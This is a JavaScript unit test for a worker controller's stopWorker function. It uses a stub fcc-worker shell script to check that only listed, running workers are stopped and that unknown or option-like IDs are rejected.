test('only an fcc-worker that is on the list and at work is stopped', { skip: process.platform === 'win32' ? 'sh' : false }, async () => {
  const box = mkdtempSync(path.join(tmpdir(), 'hmw-'))
  try {
    const fcc = path.join(box, 'fcc-worker')
    writeFileSync(fcc, `#!/bin/sh\nif [ "$1" = status ]; then printf 'w-1  running  A\\nw-2  queued  B\\nw-3  done  C\\n'; else printf '%s|' "$@" >> "${box}/log"; fi\n`)
    chmodSync(fcc, 0o755)
    const m = createMachine({ tmux: null, fcc, env: { PATH: process.env.PATH ?? '' }, ownSocket: 'haszno-blue', socketDir: box })
    await assert.rejects(m.stopWorker('fcc:w-1', () => false), /[Ss]topped/)
    await m.stopWorker('fcc:w-1', (now) => now.id === 'fcc:w-1')
    await m.stopWorker('fcc:w-2')
    await assert.rejects(m.stopWorker('fcc:w-3'), /not running/)
    for (const id of ['fcc:all', 'fcc:--help', 'tmux:default:%1']) await assert.rejects(m.stopWorker(id), /no such agent/)
    assert.equal(readFileSync(path.join(box, 'log'), 'utf8'), 'stop|w-1|stop|w-2|')
  } finally { rmSync(box, { recursive: true, force: true }) }
})
